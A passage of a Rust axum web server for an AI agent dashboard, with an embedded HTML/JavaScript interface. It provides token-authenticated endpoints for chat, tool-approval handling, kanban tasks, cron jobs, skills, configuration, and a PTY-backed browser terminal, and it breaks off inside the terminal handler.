use axum::extract::ws::{Message, WebSocket};
use axum::extract::{Query, State, WebSocketUpgrade};
use axum::http::{header, HeaderMap, StatusCode};
use axum::response::{Html, IntoResponse, Response};
use axum::routing::get;
use axum::{Json, Router};
use futures_util::{SinkExt, StreamExt};
use portable_pty::{native_pty_system, CommandBuilder, PtySize};
use saif_config::{
    atomic_yaml_write, load_config, parse_approval_command, ApprovalBroker, PendingApprovalInfo,
    ProfileScope, SaifConfig,
};
use saif_core::{AgentEvent, AgentRunner, TurnOptions};
use saif_cron::CronStore;
use saif_persistence::{KanbanStore, PersistenceStore, SqliteStore};
use saif_rpc_contract::{
    default_command_catalog, CronJobView, GatewayEvent, KanbanCardView, PromptSubmitParams,
    RpcRequest, RpcResponse, SkillSummaryView, StatusSnapshot,
};
use saif_skills::SkillStore;
use serde::Deserialize;
use serde_json::{json, Value};
use std::collections::HashMap;
use std::io::{Read, Write};
use std::net::SocketAddr;
use std::path::{Path, PathBuf};
use std::sync::Arc;
use tokio::sync::mpsc;
use tokio_util::sync::CancellationToken;
use tracing::info;
use uuid::Uuid;

const WASM_BYTES: &[u8] = include_bytes!("../assets/saif_web_ui.wasm");
const DASHBOARD_CSP: &str = "default-src 'self'; script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval'; style-src 'self' 'unsafe-inline'; connect-src 'self' ws: wss:; img-src 'self' data:";

#[derive(Clone)]
pub struct WebState {
    pub session_token: String,
    pub headless: bool,
    pub profile: Arc<ProfileScope>,
    pub config: Arc<SaifConfig>,
    pub store: Option<SqliteStore>,
    pub agent: AgentRunner,
    pub pty_program: String,
    pub pty_args: Vec<String>,
    pub cwd: PathBuf,
}

#[derive(Debug, Deserialize)]
pub struct TokenQuery {
    pub token: Option<String>,
}

const DASHBOARD_HTML: &str = r#"<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8" />
  <title>Saif Agent Dashboard</title>
  <style>
    :root { --bg:#0d1117; --card:#161b22; --border:#30363d; --fg:#e6edf3; --accent:#58a6ff; --warn:#f0883e; }
    * { box-sizing: border-box; }
    body { font-family: ui-monospace, SFMono-Regular, Menlo, monospace; background: var(--bg); color: var(--fg); margin: 0; padding: 16px; }
    header { display:flex; align-items:center; justify-content:space-between; border-bottom:1px solid var(--border); padding-bottom:12px; margin-bottom:16px; }
    nav { display:flex; gap:8px; flex-wrap:wrap; }
    button { background: var(--card); color: var(--fg); border:1px solid var(--border); padding:6px 12px; border-radius:6px; cursor:pointer; font:inherit; }
    button.active { border-color: var(--accent); color: var(--accent); }
    .panel { display:none; border:1px solid var(--border); border-radius:8px; padding:16px; background:var(--card); }
    .panel.active { display:block; }
    pre { background:#090c10; border:1px solid var(--border); padding:12px; border-radius:6px; overflow:auto; max-height:360px; }
    input, textarea { width:100%; background:#090c10; color:var(--fg); border:1px solid var(--border); border-radius:6px; padding:8px; font:inherit; margin:6px 0; }
    .grid { display:grid; grid-template-columns: repeat(auto-fit, minmax(220px, 1fr)); gap:12px; }
    .card { border:1px solid var(--border); padding:10px; border-radius:6px; background:#0d1117; }
  </style>
</head>
<body>
  <header>
    <div><strong>Saif Agent</strong> <span style="color:var(--warn)">Pure-Rust WASM Control Plane</span></div>
    <nav>
      <button class="active" onclick="showTab('chat',this)">Chat</button>
      <button onclick="showTab('terminal',this)">Terminal (PTY)</button>
      <button onclick="showTab('kanban',this)">Kanban</button>
      <button onclick="showTab('cron',this)">Cron</button>
      <button onclick="showTab('skills',this)">Skills</button>
      <button onclick="showTab('config',this)">Config</button>
    </nav>
  </header>
  <section id="tab-chat" class="panel active">
    <pre id="chat-log">Connecting to /ws...</pre>
    <input id="chat-input" placeholder="Send prompt to Saif (/skill, /steer)..." />
    <button onclick="sendChat()">Send Prompt</button>
  </section>
  <section id="tab-terminal" class="panel">
    <pre id="pty-screen"></pre>
    <input id="pty-cmd" placeholder="Type shell input + Enter..." onkeydown="if(event.key==='Enter')sendPty()" />
    <button onclick="connectPty()">Reconnect PTY (100x30 RESIZE)</button>
  </section>
  <section id="tab-kanban" class="panel">
    <div style="display:flex;gap:8px;"><input id="kb-title" placeholder="New task title..." /><button onclick="createKanban()">Create Task</button></div>
    <div id="kb-list" class="grid"></div>
  </section>
  <section id="tab-cron" class="panel"><pre id="cron-list"></pre></section>
  <section id="tab-skills" class="panel"><pre id="skills-list"></pre></section>
  <section id="tab-config" class="panel">
    <input id="cfg-model" placeholder="Model override" />
    <input id="cfg-skin" placeholder="Skin (default, ares, mono, slate)" />
    <button onclick="saveConfig()">Save Config</button>
    <pre id="cfg-json"></pre>
  </section>
  <script>
    const q = new URLSearchParams(location.search);
    const tok = q.get('token') || '';
    const hdr = () => tok ? { 'Authorization': 'Bearer ' + tok, 'Content-Type': 'application/json' } : { 'Content-Type': 'application/json' };
    function showTab(name, btn) {
      document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
      document.querySelectorAll('nav button').forEach(b => b.classList.remove('active'));
      document.getElementById('tab-' + name).classList.add('active');
      if (btn) btn.classList.add('active');
      if (name === 'kanban') loadKanban();
      if (name === 'cron') loadCron();
      if (name === 'skills') loadSkills();
      if (name === 'config') loadConfig();
    }
    let ws, pty;
    const chatLines = [];
    let chatStreaming = false;
    function renderChat() {
      const el = document.getElementById('chat-log');
      el.textContent = chatLines.join('\n');
      el.scrollTop = el.scrollHeight;
    }
    // Mirrors DashboardUiState::apply_event for browsers where the WASM module is unavailable.
    function chatApplyJs(ev) {
      switch (ev.type) {
        case 'message_delta':
          if (chatStreaming && chatLines.length) chatLines[chatLines.length - 1] += ev.delta;
          else chatLines.push(ev.delta);
          chatStreaming = true;
          break;
        case 'message_complete':
          if (chatStreaming && chatLines.length) chatLines[chatLines.length - 1] = ev.content;
          else chatLines.push(ev.content);
          chatStreaming = false;
          break;
        case 'tool_start':
          chatStreaming = false;
          chatLines.push('[tool start: ' + ev.name + ']');
          break;
        case 'tool_complete':
          chatStreaming = false;
          chatLines.push('[tool ' + ev.name + ': ' + (ev.ok ? 'ok' : 'err') + ']');
          break;
        case 'request_cancel':
          chatStreaming = false;
          break;
        default: break;
      }
    }
    function chatApply(ev) {
      const transcript = wasmApplyEvent(JSON.stringify(ev));
      if (transcript !== null) {
        chatLines.length = 0;
        if (transcript) chatLines.push(...transcript.split('\n'));
      } else {
        chatApplyJs(ev);
      }
      renderChat();
    }
    // Injects a standalone line (user prompt / error / status) without clobbering a streaming reply.
    function chatNotice(text) {
      chatApply({ type: 'request_cancel', request_id: 'ui' });
      chatApply({ type: 'message_complete', session_id: 'web-main', content: text });
    }
    function connectWs() {
      const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
      ws = new WebSocket(proto + location.host + '/ws?token=' + encodeURIComponent(tok));
      ws.onmessage = e => {
        let msg;
        try { msg = JSON.parse(e.data); } catch (_) { return; }
        if (msg.method === 'event' && msg.params && msg.params.type) {
          chatApply(msg.params);
        } else if (msg.method === 'approval.required' && msg.params) {
          chatNotice('[approval required ' + msg.params.id + '] ' + msg.params.command + ' (' + msg.params.reason + ') — reply /approve ' + msg.params.id + ' or /deny ' + msg.params.id);
        } else if (msg.result && typeof msg.result.resolved === 'boolean') {
          if (msg.result.resolved && msg.result.approval) {
            chatNotice('[approval ' + (msg.result.approved ? 'approved' : 'denied') + ' ' + msg.result.approval.id + ']');
          } else {
            chatNotice('[no matching pending approval]');
          }
        } else if (msg.error) {
          chatNotice('[error ' + msg.error.code + ': ' + msg.error.message + ']');
        }
      };
      ws.onclose = () => chatNotice('[disconnected]');
    }
    function sendChat() {
      const el = document.getElementById('chat-input');
      if (ws && el.value) {
        chatNotice('> ' + el.value);
        ws.send(JSON.stringify({ jsonrpc:'2.0', id: Date.now(), method:'prompt.submit', params:{ session_id:'web-main', prompt:el.value, steer:false } }));
      }
      el.value = '';
    }
    let saifWasm = null;
    async function initWasm() {
      try {
        const res = await fetch('/assets/saif_web_ui.wasm');
        if (!res.ok) return;
        const buf = await res.arrayBuffer();
        const mod = await WebAssembly.instantiate(buf, {});
        saifWasm = mod.instance.exports;
        if (saifWasm.saif_ui_init) saifWasm.saif_ui_init();
      } catch (_) {}
    }
    // Copies `text` into WASM memory, calls `fnName(ptr, len)`, and returns the module's output buffer.
    function wasmCallText(fnName, text) {
      if (!saifWasm || !saifWasm.saif_wasm_alloc || !saifWasm[fnName]) return null;
      const bytes = new TextEncoder().encode(text);
      const cap = Math.max(bytes.length, 1);
      const ptr = saifWasm.saif_wasm_alloc(cap);
      new Uint8Array(saifWasm.memory.buffer, ptr, bytes.length).set(bytes);
      const outLen = saifWasm[fnName](ptr, bytes.length);
      saifWasm.saif_wasm_dealloc(ptr, cap);
      const outPtr = saifWasm.saif_ui_output_ptr();
      return new TextDecoder().decode(new Uint8Array(saifWasm.memory.buffer, outPtr, outLen));
    }
    function wasmFeedPty(text) { return wasmCallText('saif_ui_feed_pty', text); }
    // Returns the full transcript (joined by newlines) after applying one GatewayEvent, or null without WASM.
    function wasmApplyEvent(json) { return wasmCallText('saif_ui_apply_event', json); }
    function connectPty() {
      const proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
      pty = new WebSocket(proto + location.host + '/api/pty?token=' + encodeURIComponent(tok));
      pty.onopen = () => {
        if (saifWasm && saifWasm.saif_ui_resize) saifWasm.saif_ui_resize(100, 30);
        pty.send('\x1b[RESIZE:100;30]');
      };
      pty.onmessage = async e => {
        const t = e.data instanceof Blob ? await e.data.text() : e.data;
        const screen = document.getElementById('pty-screen');
        const rendered = wasmFeedPty(t);
        if (rendered !== null) screen.textContent = rendered;
        else screen.textContent += t;
      };
    }
    initWasm();
    function sendPty() { const el = document.getElementById('pty-cmd'); if (pty) pty.send(el.value + '\n'); el.value = ''; }
    async function loadKanban() {
      const r = await fetch('/api/kanban?token=' + encodeURIComponent(tok), { headers: hdr() }).then(r => r.json());
      document.getElementById('kb-list').innerHTML = (r.tasks||[]).map(t => `<div class="card"><b>${t.title}</b><div>${t.status}</div></div>`).join('');
    }
    async function createKanban() {
      const title = document.getElementById('kb-title').value;
      if (!title) return;
      await fetch('/api/kanban?token=' + encodeURIComponent(tok), { method:'POST', headers: hdr(), body: JSON.stringify({ action:'create', title }) });
      document.getElementById('kb-title').value = '';
      loadKanban();
    }
    async function loadCron() { document.getElementById('cron-list').textContent = JSON.stringify(await fetch('/api/cron?token=' + encodeURIComponent(tok), { headers: hdr() }).then(r => r.json()), null, 2); }
    async function loadSkills() { document.getElementById('skills-list').textContent = JSON.stringify(await fetch('/api/skills?token=' + encodeURIComponent(tok), { headers: hdr() }).then(r => r.json()), null, 2); }
    async function loadConfig() { document.getElementById('cfg-json').textContent = JSON.stringify(await fetch('/api/config?token=' + encodeURIComponent(tok), { headers: hdr() }).then(r => r.json()), null, 2); }
    async function saveConfig() {
      const body = { model: document.getElementById('cfg-model').value || undefined, skin: document.getElementById('cfg-skin').value || undefined };
      await fetch('/api/config?token=' + encodeURIComponent(tok), { method:'PUT', headers: hdr(), body: JSON.stringify(body) });
      loadConfig();
    }
    connectWs();
  </script>
</body>
</html>"#;

fn check_auth(headers: &HeaderMap, query: &TokenQuery, expected: &str) -> bool {
    if let Some(q) = &query.token {
        if q == expected {
            return true;
        }
    }
    if let Some(auth) = headers.get("authorization").and_then(|v| v.to_str().ok()) {
        if let Some(bearer) = auth.strip_prefix("Bearer ") {
            return bearer.trim() == expected;
        }
    }
    false
}

pub fn build_web_router(state: WebState) -> Router {
    let shared = Arc::new(state);
    Router::new()
        .route("/", get(index_handler))
        .route("/assets/saif_web_ui.wasm", get(wasm_asset_handler))
        .route("/favicon.ico", get(not_found_handler))
        .route("/health", get(health_handler))
        .route("/api/status", get(status_handler))
        .route("/api/sessions", get(sessions_handler))
        .route(
            "/api/config",
            get(config_handler).put(update_config_handler),
        )
        .route(
            "/api/kanban",
            get(kanban_list_handler).post(kanban_action_handler),
        )
        .route("/api/cron", get(cron_list_handler))
        .route("/api/skills", get(skills_list_handler))
        .route("/ws", get(rpc_ws_handler))
        .route("/api/pty", get(pty_ws_handler))
        .fallback(not_found_handler)
        .with_state(shared)
}

pub async fn run_web_server(addr: SocketAddr, state: WebState) -> anyhow::Result<()> {
    let token = state.session_token.clone();
    let headless = state.headless;
    let router = build_web_router(state);
    let listener = tokio::net::TcpListener::bind(addr).await?;
    info!("saif-web listening on http://{addr} (headless={headless}, token={token})");
    axum::serve(listener, router).await?;
    Ok(())
}

async fn index_handler(State(state): State<Arc<WebState>>) -> Response {
    if state.headless || std::env::var("SAIF_SERVE_HEADLESS").as_deref() == Ok("1") {
        return (StatusCode::NOT_FOUND, "Headless serve mode: SPA disabled").into_response();
    }
    (
        StatusCode::OK,
        [(header::CONTENT_SECURITY_POLICY, DASHBOARD_CSP)],
        Html(DASHBOARD_HTML),
    )
        .into_response()
}

async fn wasm_asset_handler() -> Response {
    (
        StatusCode::OK,
        [
            (header::CONTENT_TYPE, "application/wasm"),
            (header::CACHE_CONTROL, "no-cache"),
        ],
        WASM_BYTES,
    )
        .into_response()
}

async fn not_found_handler() -> Response {
    (StatusCode::NOT_FOUND, "Not Found").into_response()
}

/// Liveness probe. CORS-open so the Tauri desktop shell (`tauri://localhost` origin) can poll it
/// with a standard CORS `fetch`; it exposes no data beyond `{"status":"ok"}`.
async fn health_handler() -> impl IntoResponse {
    (
        [(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*")],
        Json(json!({ "status": "ok" })),
    )
}

async fn status_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
) -> Result<Json<StatusSnapshot>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let session_count = state
        .store
        .as_ref()
        .and_then(|db| db.count_sessions().ok())
        .unwrap_or(0);
    Ok(Json(StatusSnapshot {
        version: env!("CARGO_PKG_VERSION").to_string(),
        profile: state.profile.profile_name.clone(),
        model: state.config.model.clone(),
        provider: state.config.provider.clone(),
        session_count,
        live_sessions: 1,
    }))
}

async fn sessions_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
) -> Result<Json<Value>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let list = if let Some(db) = &state.store {
        db.list_sessions(25).await.unwrap_or_default()
    } else {
        Vec::new()
    };
    Ok(Json(json!({ "sessions": list })))
}

async fn config_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
) -> Result<Json<Value>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let live_cfg = load_config(&state.profile.home_dir).unwrap_or_else(|_| (*state.config).clone());
    Ok(Json(serde_json::to_value(live_cfg).unwrap_or(Value::Null)))
}

#[derive(Debug, Deserialize)]
struct ConfigPatchRequest {
    model: Option<String>,
    provider: Option<String>,
    skin: Option<String>,
    language: Option<String>,
    terminal_backend: Option<String>,
}

async fn update_config_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
    Json(patch): Json<ConfigPatchRequest>,
) -> Result<Json<Value>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let mut cfg = load_config(&state.profile.home_dir).unwrap_or_else(|_| (*state.config).clone());
    if let Some(m) = patch.model.filter(|s| !s.trim().is_empty()) {
        cfg.model = m;
    }
    if let Some(p) = patch.provider.filter(|s| !s.trim().is_empty()) {
        cfg.provider = p;
    }
    if let Some(s) = patch.skin.filter(|s| !s.trim().is_empty()) {
        cfg.display.skin = s;
    }
    if let Some(l) = patch.language.filter(|s| !s.trim().is_empty()) {
        cfg.display.language = l;
    }
    if let Some(b) = patch.terminal_backend.filter(|s| !s.trim().is_empty()) {
        cfg.terminal.backend = b;
    }
    atomic_yaml_write(&state.profile.config_path(), &cfg)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
    Ok(Json(json!({ "updated": true, "config": cfg })))
}

async fn kanban_list_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
) -> Result<Json<Value>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let kb = KanbanStore::open(&state.profile.kanban_db_path())
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
    let tasks = kb
        .list_tasks(None)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
    let cards: Vec<KanbanCardView> = tasks
        .into_iter()
        .map(|t| KanbanCardView {
            id: t.id,
            title: t.title,
            status: format!("{:?}", t.status).to_ascii_lowercase(),
            assignee: t.assignee,
            priority: t.priority,
        })
        .collect();
    Ok(Json(json!({ "tasks": cards })))
}

#[derive(Debug, Deserialize)]
struct KanbanPostRequest {
    action: String,
    title: Option<String>,
    body: Option<String>,
    assignee: Option<String>,
    task_id: Option<String>,
    summary: Option<String>,
}

async fn kanban_action_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
    Json(req): Json<KanbanPostRequest>,
) -> Result<Json<Value>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let kb = KanbanStore::open(&state.profile.kanban_db_path())
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
    match req.action.as_str() {
        "create" => {
            let title = req.title.as_deref().ok_or(StatusCode::BAD_REQUEST)?;
            let task = kb
                .create_task(title, req.body.as_deref(), req.assignee.as_deref(), 0, &[])
                .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
            Ok(Json(json!({ "success": true, "task": task })))
        }
        "complete" => {
            let tid = req.task_id.as_deref().ok_or(StatusCode::BAD_REQUEST)?;
            kb.complete_task(tid, req.summary.as_deref().unwrap_or("done"))
                .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
            Ok(Json(json!({ "success": true, "task_id": tid })))
        }
        "unblock" => {
            let tid = req.task_id.as_deref().ok_or(StatusCode::BAD_REQUEST)?;
            kb.unblock_task(tid)
                .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;
            Ok(Json(json!({ "success": true, "task_id": tid })))
        }
        _ => Err(StatusCode::BAD_REQUEST),
    }
}

async fn cron_list_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
) -> Result<Json<Value>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let store = CronStore::new(state.profile.cron_dir());
    let jobs = store.load_jobs().unwrap_or_default();
    let views: Vec<CronJobView> = jobs
        .into_iter()
        .map(|j| CronJobView {
            id: j.id,
            name: j.name,
            enabled: j.enabled,
            next_run_at: j.next_run_at,
            last_status: j.last_status,
        })
        .collect();
    Ok(Json(json!({ "jobs": views })))
}

async fn skills_list_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
) -> Result<Json<Value>, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    let store = SkillStore::new(state.profile.skills_dir(), &state.config.skills.disabled);
    let views: Vec<SkillSummaryView> = store
        .list_skills()
        .into_iter()
        .map(|s| SkillSummaryView {
            name: s.name,
            category: s.category,
            description: s.prompt_description,
        })
        .collect();
    Ok(Json(json!({ "skills": views })))
}

async fn rpc_ws_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
    ws: WebSocketUpgrade,
) -> Result<Response, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    Ok(ws.on_upgrade(move |socket| handle_rpc_ws(socket, state)))
}

fn resolve_approval_json(
    home_dir: &Path,
    session_id: Option<&str>,
    request_id: Option<&str>,
    approved: bool,
) -> Value {
    let resolved = ApprovalBroker::global().resolve(home_dir, session_id, request_id, approved);
    json!({
        "resolved": resolved.is_some(),
        "approved": approved,
        "approval": resolved
    })
}

async fn handle_rpc_ws(socket: WebSocket, state: Arc<WebState>) {
    let (mut sender, mut receiver) = socket.split();
    let (out_tx, mut out_rx) = mpsc::unbounded_channel::<Message>();
    let writer_task = tokio::spawn(async move {
        while let Some(msg) = out_rx.recv().await {
            if sender.send(msg).await.is_err() {
                break;
            }
        }
    });

    let ready = json!({
        "jsonrpc": "2.0",
        "method": "event",
        "params": GatewayEvent::GatewayReady {
            version: env!("CARGO_PKG_VERSION").to_string(),
            profile: state.profile.profile_name.clone(),
            skin_name: state.config.display.skin.clone(),
        }
    });
    let _ = out_tx.send(Message::Text(ready.to_string().into()));

    type ActiveTurnMap = Arc<
        tokio::sync::Mutex<HashMap<String, (CancellationToken, mpsc::UnboundedSender<String>)>>,
    >;
    let active_turns: ActiveTurnMap = Arc::new(tokio::sync::Mutex::new(HashMap::new()));

    while let Some(Ok(msg)) = receiver.next().await {
        let Message::Text(raw) = msg else {
            continue;
        };
        let Ok(req) = serde_json::from_str::<RpcRequest>(&raw) else {
            continue;
        };
        match req.method.as_str() {
            "commands.catalog" => {
                let resp = RpcResponse::ok(
                    req.id,
                    serde_json::to_value(default_command_catalog()).unwrap_or(Value::Null),
                );
                let _ = out_tx.send(Message::Text(
                    serde_json::to_string(&resp).unwrap_or_default().into(),
                ));
            }
            "approval.resolve" => {
                let approved = req
                    .params
                    .get("approved")
                    .and_then(|v| v.as_bool())
                    .or_else(|| {
                        req.params
                            .get("decision")
                            .and_then(|v| v.as_str())
                            .and_then(|d| match d.trim().to_ascii_lowercase().as_str() {
                                "approve" | "approved" | "allow" | "yes" => Some(true),
                                "deny" | "denied" | "reject" | "no" => Some(false),
                                _ => None,
                            })
                    });
                let resp = if let Some(approved) = approved {
                    let sid = req.params.get("session_id").and_then(|v| v.as_str());
                    let rid = req
                        .params
                        .get("request_id")
                        .or_else(|| req.params.get("id"))
                        .and_then(|v| v.as_str());
                    RpcResponse::ok(
                        req.id,
                        resolve_approval_json(&state.profile.home_dir, sid, rid, approved),
                    )
                } else {
                    RpcResponse::err(req.id, -32602, "missing boolean 'approved' param")
                };
                let _ = out_tx.send(Message::Text(
                    serde_json::to_string(&resp).unwrap_or_default().into(),
                ));
            }
            "approval.list" => {
                let sid = req.params.get("session_id").and_then(|v| v.as_str());
                let pending = ApprovalBroker::global().list_pending(&state.profile.home_dir, sid);
                let resp = RpcResponse::ok(req.id, json!({ "pending": pending }));
                let _ = out_tx.send(Message::Text(
                    serde_json::to_string(&resp).unwrap_or_default().into(),
                ));
            }
            "turn.cancel" => {
                let sid = req
                    .params
                    .get("session_id")
                    .and_then(|v| v.as_str())
                    .unwrap_or("web-main")
                    .to_string();
                let cancelled = if let Some((tok, _)) = active_turns.lock().await.remove(&sid) {
                    tok.cancel();
                    true
                } else {
                    false
                };
                if cancelled {
                    let note = json!({
                        "jsonrpc": "2.0",
                        "method": "event",
                        "params": GatewayEvent::RequestCancel { request_id: sid }
                    });
                    let _ = out_tx.send(Message::Text(note.to_string().into()));
                }
                let resp = RpcResponse::ok(req.id, json!({ "cancelled": cancelled }));
                let _ = out_tx.send(Message::Text(
                    serde_json::to_string(&resp).unwrap_or_default().into(),
                ));
            }
            "prompt.submit" => {
                let params: PromptSubmitParams =
                    serde_json::from_value(req.params).unwrap_or(PromptSubmitParams {
                        session_id: format!("ws-{}", &Uuid::new_v4().to_string()[..8]),
                        prompt: String::new(),
                        steer: false,
                    });

                if let Some((approved, request_id)) = parse_approval_command(&params.prompt) {
                    let sid = (!params.session_id.trim().is_empty())
                        .then_some(params.session_id.as_str());
                    let payload = resolve_approval_json(
                        &state.profile.home_dir,
                        sid,
                        request_id.as_deref(),
                        approved,
                    );
                    let resp = RpcResponse::ok(req.id, payload);
                    let _ = out_tx.send(Message::Text(
                        serde_json::to_string(&resp).unwrap_or_default().into(),
                    ));
                    continue;
                }

                if params.steer {
                    let steered = if let Some((_, steer_tx)) =
                        active_turns.lock().await.get(&params.session_id)
                    {
                        steer_tx.send(params.prompt.clone()).is_ok()
                    } else {
                        false
                    };
                    let resp = RpcResponse::ok(req.id, json!({ "steered": steered }));
                    let _ = out_tx.send(Message::Text(
                        serde_json::to_string(&resp).unwrap_or_default().into(),
                    ));
                    continue;
                }

                let state_clone = Arc::clone(&state);
                let out_tx_clone = out_tx.clone();
                let active_clone = Arc::clone(&active_turns);
                let cancel = CancellationToken::new();
                let (steer_tx, mut steer_rx) = mpsc::unbounded_channel();
                active_turns
                    .lock()
                    .await
                    .insert(params.session_id.clone(), (cancel.clone(), steer_tx));

                tokio::spawn(async move {
                    let (ev_tx, mut ev_rx) = mpsc::unbounded_channel();
                    let (apr_tx, mut apr_rx) = mpsc::unbounded_channel::<PendingApprovalInfo>();
                    let approval_guard = ApprovalBroker::global().register_session_notifier(
                        &state_clone.profile.home_dir,
                        &params.session_id,
                        Arc::new(move |info| {
                            let _ = apr_tx.send(info);
                        }),
                    );
                    let sid_ev = params.session_id.clone();
                    let out_ev = out_tx_clone.clone();
                    let forwarder = tokio::spawn(async move {
                        let mut ev_open = true;
                        let mut apr_open = true;
                        while ev_open || apr_open {
                            tokio::select! {
                                ev = ev_rx.recv(), if ev_open => match ev {
                                    Some(ev) => {
                                        let gw_ev = match ev {
                                            AgentEvent::ContentDelta(delta) => {
                                                Some(GatewayEvent::MessageDelta {
                                                    session_id: sid_ev.clone(),
                                                    delta,
                                                })
                                            }
                                            AgentEvent::ThinkingDelta(delta) => {
                                                Some(GatewayEvent::ThinkingDelta {
                                                    session_id: sid_ev.clone(),
                                                    delta,
                                                })
                                            }
                                            AgentEvent::ToolStart { name, arguments } => {
                                                Some(GatewayEvent::ToolStart {
                                                    session_id: sid_ev.clone(),
                                                    name,
                                                    arguments,
                                                })
                                            }
                                            AgentEvent::ToolComplete {
                                                name,
                                                output_preview,
                                                ok,
                                            } => Some(GatewayEvent::ToolComplete {
                                                session_id: sid_ev.clone(),
                                                name,
                                                ok,
                                                preview: output_preview,
                                            }),
                                            _ => None,
                                        };
                                        if let Some(event_obj) = gw_ev {
                                            let note = json!({
                                                "jsonrpc": "2.0",
                                                "method": "event",
                                                "params": event_obj
                                            });
                                            if out_ev.send(Message::Text(note.to_string().into())).is_err() {
                                                break;
                                            }
                                        }
                                    }
                                    None => ev_open = false,
                                },
                                apr = apr_rx.recv(), if apr_open => match apr {
                                    Some(info) => {
                                        let note = json!({
                                            "jsonrpc": "2.0",
                                            "method": "approval.required",
                                            "params": info
                                        });
                                        if out_ev.send(Message::Text(note.to_string().into())).is_err() {
                                            break;
                                        }
                                    }
                                    None => apr_open = false,
                                },
                            }
                        }
                    });

                    let opts = TurnOptions {
                        session_id: Some(params.session_id.clone()),
                        source: "web".to_string(),
                        cwd: state_clone.cwd.clone(),
                        ..TurnOptions::default()
                    };
                    let outcome = ProfileScope::run_scoped(
                        Arc::clone(&state_clone.profile),
                        state_clone.agent.run_conversation(
                            &params.prompt,
                            None,
                            opts,
                            Some(ev_tx),
                            cancel,
                            Some(&mut steer_rx),
                        ),
                    )
                    .await;
                    drop(approval_guard);
                    let _ = forwarder.await;
                    active_clone.lock().await.remove(&params.session_id);

                    let resp = match outcome {
                        Ok(out) => {
                            let done_note = json!({
                                "jsonrpc": "2.0",
                                "method": "event",
                                "params": GatewayEvent::MessageComplete {
                                    session_id: out.session_id.clone(),
                                    content: out.final_response.clone(),
                                }
                            });
                            let _ = out_tx_clone.send(Message::Text(done_note.to_string().into()));
                            RpcResponse::ok(
                                req.id,
                                json!({
                                    "session_id": out.session_id,
                                    "final_response": out.final_response
                                }),
                            )
                        }
                        Err(e) => RpcResponse::err(req.id, -32000, e.to_string()),
                    };
                    let _ = out_tx_clone.send(Message::Text(
                        serde_json::to_string(&resp).unwrap_or_default().into(),
                    ));
                });
            }
            other => {
                let resp = RpcResponse::err(req.id, -32601, format!("method not found: {other}"));
                let _ = out_tx.send(Message::Text(
                    serde_json::to_string(&resp).unwrap_or_default().into(),
                ));
            }
        }
    }

    for (_, (tok, _)) in active_turns.lock().await.drain() {
        tok.cancel();
    }
    drop(out_tx);
    let _ = writer_task.await;
}

async fn pty_ws_handler(
    State(state): State<Arc<WebState>>,
    headers: HeaderMap,
    Query(q): Query<TokenQuery>,
    ws: WebSocketUpgrade,
) -> Result<Response, StatusCode> {
    if !check_auth(&headers, &q, &state.session_token) {
        return Err(StatusCode::UNAUTHORIZED);
    }
    Ok(ws.on_upgrade(move |socket| handle_pty_ws(socket, state)))
}

async fn handle_pty_ws(socket: WebSocket, state: Arc<WebState>) {
    let pty_system = native_pty_system();
    let Ok(pair) = pty_system.openpty(PtySize {
        rows: 24,
        cols: 80,
        pixel_width: 0,
        pixel_height: 0,
    }) else {
        return;
    };

    let mut cmd = CommandBuilder::new(&state.pty_program);
    for arg in &state.pty_args {
        cmd.arg(arg);
    }
    cmd.cwd(&state.cwd);
    let Ok(mut child) = pair.slave.spawn_command(cmd) else {
        return;
    };
    drop(pair.slave);

    let Ok(mut reader) = pair.master.try_clone_reader() else {
        return;
    };
    let Ok(mut writer) = pair.master.take_writer() else {
        return;
    };

    let (mut ws_tx, mut ws_rx) = socket.split();
    let (out_tx, mut out_rx) = mpsc::unbounded_channel::<Vec<u8>>();

    std::thread::spawn(move || {
        let mut buf = [0u8; 4096];
        while let Ok(n) = reader.read(&mut buf) {
            if n == 0 {
                break;
            }
            if out_tx.send(buf[..n].to_vec()).is_err() {
                break;
            }
        }
    });

    let write_task = tokio::spawn(async move {
